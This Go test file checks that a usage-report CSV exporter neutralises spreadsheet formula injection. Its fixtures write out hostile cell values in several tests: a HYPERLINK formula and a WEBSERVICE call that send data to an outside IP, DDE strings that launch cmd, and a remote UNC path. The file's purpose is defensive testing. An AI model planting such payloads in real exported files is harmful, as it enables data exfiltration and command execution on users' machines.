package usage

import (
	"bytes"
	"encoding/csv"
	"errors"
	"io/fs"
	"math/rand"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"
)

// A relay's reply, a vendor's error and a caller's model go into the CSV as
// words, never as a formula the spreadsheet that opens it runs.
func TestCSVRunsNothing(t *testing.T) {
	const link = `=HYPERLINK("http://198.51.100.7/?"&A2,"ok")`
	row := Row{Record: Record{Time: time.Date(2026, 12, 27, 8, 0, 0, 0, time.UTC), Agent: "codex", Provider: "relay",
		Requested: `@SUM(1+1)*cmd|' /C calc'!A0`, Model: "@cf/meta/llama-3.1-8b-instruct", Served: link,
		Error: `bad request;=WEBSERVICE("http://198.51.100.7/")`, Status: 400}}
	var b strings.Builder
	if err := WriteSheet(&b, []Row{row}); err != nil {
		t.Fatal(err)
	}
	cells, err := csv.NewReader(strings.NewReader(b.String())).ReadAll()
	if err != nil || len(cells) != 2 {
		t.Fatalf("%v %q", err, b.String())
	}
	for col, want := range map[string]string{
		"requested_model": `'@SUM(1+1)*cmd|' /C calc'!A0`,
		"model":           "@cf/meta/llama-3.1-8b-instruct",
		"served_model":    "'" + link,
		"error_message":   `bad request;'=WEBSERVICE("http://198.51.100.7/")`,
	} {
		if got := cells[1][slices.Index(CSVHeader, col)]; got != want {
			t.Errorf("%s = %q, want %q", col, got, want)
		}
	}
}

// What hands the user a CSV writes it with WriteSheet, not WriteCSV.
func TestCSVIsWrittenAsASheet(t *testing.T) {
	seen := 0
	err := filepath.WalkDir("..", func(p string, d fs.DirEntry, err error) error {
		if err != nil || d.IsDir() || !strings.HasSuffix(p, ".go") || strings.HasSuffix(p, "_test.go") {
			return err
		}
		b, err := os.ReadFile(p)
		if bytes.Contains(b, []byte(".WriteCSV(")) {
			t.Errorf("%s writes a CSV whose cells a spreadsheet may run: use WriteSheet", p)
		}
		seen += bytes.Count(b, []byte(".WriteSheet("))
		return err
	})
	if err != nil || seen < 3 {
		t.Fatalf("%v, %d calls of WriteSheet found", err, seen)
	}
}

// Everything but the words that would run is as WriteCSV has it, and a
// writer that fails ends it.
func TestWriteSheetIsWriteCSV(t *testing.T) {
	var rows []Row
	for i := range 500 {
		rows = append(rows, Row{Record: Record{Time: time.Unix(int64(1e9+i), 0).UTC(), Agent: "claude", Model: "claude-opus-5",
			Error: "line one\nline \"two\", three", Status: 500, Input: i}})
	}
	var a, b strings.Builder
	if err := errors.Join(WriteCSV(&a, rows), WriteSheet(&b, rows)); err != nil || a.String() != b.String() {
		t.Fatalf("%v, %d bytes and %d", err, a.Len(), b.Len())
	}
	if err := WriteSheet(fullDisk{}, rows); err == nil {
		t.Fatal("a failed write isn't told")
	}
}

type fullDisk struct{}

func (fullDisk) Write([]byte) (int, error) { return 0, errors.New("no space left") }

func TestCSVCell(t *testing.T) {
	for in, want := range map[string]string{
		"":                            "",
		"gpt-5.1":                     "gpt-5.1",
		"a=b":                         "a=b",
		"-1.5":                        "-1.5",
		"+86 138 0013 8000":           "+86 138 0013 8000",
		"@preset/fast":                "@preset/fast",
		"HTTP 400: x; y = z":          "HTTP 400: x; y = z",
		"=1":                          "'=1",
		"＝1":                          "'＝1",
		" \t=1":                       " \t'=1",
		"\ufeff=1":                    "\ufeff'=1",
		"+HYPERLINK(1)":               "'+HYPERLINK(1)",
		`-2+cmd|'x'!A1`:               `'-2+cmd|'x'!A1`,
		`+'\\198.51.100.7\s\[x]S'!A1`: `'+'\\198.51.100.7\s\[x]S'!A1`,
		"x\n=1":                       "x\n'=1",
		`x;"=1&"`:                     `x;"'=1&"`,
		// not UTF-8, at the end and before more
		"\xff":       "\xff",
		"\xff=1":     "\xff=1",
		"\ufeff\xff": "\ufeff\xff",
		"+\xff":      "'+\xff",
	} {
		if got := csvCell(in); got != want {
			t.Errorf("csvCell(%q) = %q, want %q", in, got, want)
		}
	}
}

// Whatever the words are, no cell begins with = once the file is split, at
// commas or, as where the comma is the decimal mark, at semicolons.
func TestCSVCellSplitEitherWay(t *testing.T) {
	r := rand.New(rand.NewSource(1))
	parts := []string{"=", "=1", ";", ",", `"`, "\n", "\r", "\t", " ", "a", "'", "+", "@"}
	for range 20000 {
		var in strings.Builder
		for range 1 + r.Intn(7) {
			in.WriteString(parts[r.Intn(len(parts))])
		}
		var out strings.Builder
		w := csv.NewWriter(&out)
		w.Write([]string{"first", csvCell(in.String()), "last"})
		w.Flush()
		for _, comma := range []rune{',', ';'} {
			read := csv.NewReader(strings.NewReader(out.String()))
			read.Comma, read.LazyQuotes, read.FieldsPerRecord = comma, true, -1
			rows, err := read.ReadAll()
			if err != nil {
				continue // a lone quote at the end: nothing more to read
			}
			for _, cell := range slices.Concat(rows...) {
				if strings.HasPrefix(strings.TrimLeft(cell, " \t\r\n\""), "=") {
					t.Fatalf("%q split at %q: a cell is %q", in.String(), comma, cell)
				}
			}
		}
	}
}
